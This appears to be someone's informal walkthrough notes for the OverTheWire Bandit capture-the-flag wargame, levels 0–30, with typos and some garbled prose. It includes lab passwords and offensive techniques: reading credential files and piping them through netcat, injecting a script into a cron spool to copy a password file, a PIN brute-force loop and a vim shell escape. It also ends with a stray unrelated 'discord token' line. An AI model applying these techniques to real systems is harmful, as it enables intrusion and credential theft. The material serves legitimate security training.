ssh bandit16@bandit.labs.overthewire.org -p 2220

## level-0 ##

ls

cat readme

## level-1 ##

ls

cat ./-


## level-2 ##

ls -la

cat ./'--spaces in this filename--'
 

## level-3 ##

ls -la

cd inhere

cat ...Hiding-From-You

## level-4 ##

ls -la

cd inhere

ls -la

file ./*       (it will show which file in has data ASCII text)

cat ./-file07


## level-5 ##

ls -la

cd inhere

ls -la

find -readable -size 1033c ! -executable

cat ./maybehere07/.file2


## level-6 ##

ls -la

find / -user bandit7 -group bandit6 -size 33c

cat /var/lib/dpkg/info/bandit7.password

Bmnnvf82KzQlfxgAI2d1zYbr1u9pr3E3


**level-7**

ls -la

cat data.txt        (its a big file so use grep certain word)

ctrl+c

cat data.txt | grep millionth

## level-8 ##

ls -la

cat data.txt            (its also big file but you can use command sort)

whatis sort

sort data.txt | uniq -u

## level-9 ##

ls -la

cat data.txt

strings data.txt

## level-10 ##

ls -la

cat data.txt

echo "VGhlIHBhc3N3b3JkIGlzIHBZZk9ZNkh3VXNEajVyTDlVdnloVTdNQ212OHZONVJvCg==" | base64 -d     (This is base64 encode you can decode by cyber chef)


## level-11 ##

ls -la

cat data.txt

cat data.txt | tr 'A-Za-z' 'N-ZA-Mn-za-m' (This is rot13 chipper you can decode by cyber chef and also use rot13 online decoder Tool)


## level-12 ##

ls -la

cd /tmp

mkdir level12

cp ~/data.txt .

cat data.txt | head 10

xxd -r data.txt n1

ls

file n1

mv n1 n1.gz

gzip -d n1.gz

ls

file n1

mv n1 n1.bz2

bzip2 -d n1.bz2

ls

file n1

mv n1 n1.gz

gzip -d n1.gz

ls

file n1

mv n1 n1.tar

tar -xf n1.tar

ls

file data5.bin

tar -xf data5.bin

ls

file data6.bin

bzip2 -d data6.bin

ls

file data6.bin.out

tar -xf data6.bin.out

ls

file data8.bin

gzip -d data8.bin

ls

mv data8.bin data8.gz

gzip -d data8.gz

ls

cat data8


## level 13 ##

scp -P 2220 bandit13@bandit.labs.overthewire.org:/home/bandit13/sshkey.private .

FO5dwFsc0cbaIiH0h8J2eUks2vdTDwAn

chmod 600 sshkey.private

ssh -i sshkey.private bandit14@bandit.labs.overthewire.org -p 2220

## or ##

ls

cat sshkey.private

nano id_rsa

chmod 600 id_rsa

ssh -i sshkey.private bandit14@bandit.labs.overthewire.org -p 2220

last 3 command will run on local machine

## level-14 ##

cat /etc/bandit_pass/bandit14 | nc localhost 30000


## level-15 ##

openssl s_client -connect localhost:30001

pbLYuZtTg4MgaqfJx8jbA9gKKGqM68A7 (previous passwords)


## level-16 ##

nmap -sV -T4 -p 31000-32000 localhost (This command will be execute in bandit website page.)

echo 'kSkvUpMQ7lBYyCM4GBPvCvT1BfWRy0Dx' | openssl s_client -quiet -connect localhost:31790

(This command will show RSA PRIVATE KEY then you will copy RSA PRIVATE KEY then you will go to nano vim or mousepad editor create a file and save the RSA PRIVATE KEY then you will permission the file.Permission and others work will be execute in your local machine terminal.)

chmod 600 sshkey.txt

ssh -i ssh1.txt bandit17@bandit.labs.overthewire.org -p 2220

ssh bandit17@bandit.labs.overthewire.org -p 2220 -i ssh.txt

(When you run this command you could login bandit17)

cat /etc/bandit_pass/bandit17          (For showing result)





bwhen youn run ls command you could saw passwords.new and passwords.old.then if run diff command you also again you could saw two passwords.One passwords is correct for going next level.Then copy the wwrite password and go to the your local machine's terminal and type {sshandit18@bandit.labs.overthewire.org -p 2220} and then press copying passwords and you could saw as a result.
Byebye !
Connection to bandit.labs.overthewire.org closed.
And then again you will type {ssh bandit18@bandit.labs.overthewire.org -p 2220 "ls" }.Then again type copying password and as a resul you cold saw "readme" and then again type
{ssh bandit18@bandit.labs.overthewire.org -p 2220 'cat readme'}. All work will be execute in local machine terminal without  this command (diff passwords.new and passwords.old).
Within the whole work bandit level 17 and bandit level 18 will be complete.





./bandit20-do cat /etc/bandit_pass/bandit20   (level 19)


ls (suconnect)
netstat -tulpn
echo '0qXahG8ZjOVMN9Ghs7iOWsCfZyXOUbYO' | nc -lvnp 1234 &
netstat -tulpn   (When echo command is running)
./suconnect 1234                         (level 20)






ls /etc/cron.d/
cat /etc/cron.d/cronjob_bandit22
cat /usr/bin/cronjob_bandit22.sh
cat /tmp/t7O6lds9S0RqQh9aMcz6ShpAoZKF7fgv   (level 21)



ls /etc/cron.d/
cat /etc/cron.d/cronjob_bandit23
cat /usr/bin/cronjob_bandit23.sh
echo 'I am user bandit23' | md5sum
cat /tmp/.............                      (level 22)



ls /etc/cron.d/
cat /etc/cron.d/cronjob_bandit24
cat /usr/bin/cronjob_bandit24.sh
cd /var/spool/bandit24/foo
echo "cat /etc/bandit_pass/bandit24 > /tmp/syful_test.txt" > syful.sh
ls syful.sh
cat /tmp/syful_test.txt                   (level 23)



mkdir /tmp/minto004
cd /tmp/minto004
nano brute_force004.sh
#!/bin/bash
passwords=previous password
for pincode in {0000..9999}; do
	echo "$passwords $pincode"
done | nc localhost 30002 | grep -v "wrong"
chmod 777 brute_force004.sh
./brute_force004.sh

                                          (level 24)


scp -P 2220 bandit25@bandit.labs.overthewire.org:/home/bandit25/bandit26.sshkey ./bandit26_key_file
chmod 600 bandit26_key_file
ssh -i bandit26_key_file bandit26@bandit.labs.overthewire.org -p 2220
(close the terminal for --more-- command)
vi type and go to the vim editor and make shell
:set shell=/bin/bash   (type Enter)
:shell                  (type Enter)
cat /etc/bandit_pass/bandit26
                                            (level 25)

solve the 26 here when you connect 26 collect password for 27 then connect 27 otherwise 26 is not connectable directly.
./bandit27-do cat /etc/bandit_pass/bandit27   (level 26)


git clone ssh://bandit27-git@bandit.labs.overthewire.org:2220/home/bandit27-git/repo
previous passwords upsNCc7vzaRDx6oZC6GiR6ERwe1MowGB
ls
find repo
ls
README
cat README
work will be execute in local terminal in your machine  (level 27)




(cat /etc/bandit_pass/bandit28) (this command use bandit websit)  if current passwords is no working then run this command and show passwords will be accepted.
git clone ssh://bandit28-git@bandit.labs.overthewire.org:2220/home/bandit28-git/repo
previous passwords
ls
find repo
ls
README.md
cat README.md
git log
git show commit 3
git show commit 2
git show commit 1

then show passwords
All work will be execute in your local machine terminal (level 28)



(cat /etc/bandit_pass/bandit29) (this command use bandit websit)  if current passwords is no working then run this command and show passwords will be accepted.
git clone ssh://bandit29-git@bandit.labs.overthewire.org:2220/home/bandit29-git/repo
previous passwords
ls
find repo
ls
README.md
cat README.md
git branch
git branch -a
git checkout dev
git branch -a
cat README.md
then show passwords
All work will be execute in your local machine terminal (level 29)




(cat /etc/bandit_pass/bandit29) (this command use bandit websit)  if current passwords is no working then run this command and show passwords will be accepted.
git clone ssh://bandit30-git@bandit.labs.overthewire.org:2220/home/bandit30-git/repo
previous passwords
ls
find repo
ls
README.md
cat README.md
git tag
git show secret
then show passwords
All work will be execute in your local machine terminal (level 30)


Your discord token is:
3cc3f580281d1cf2627fe9db
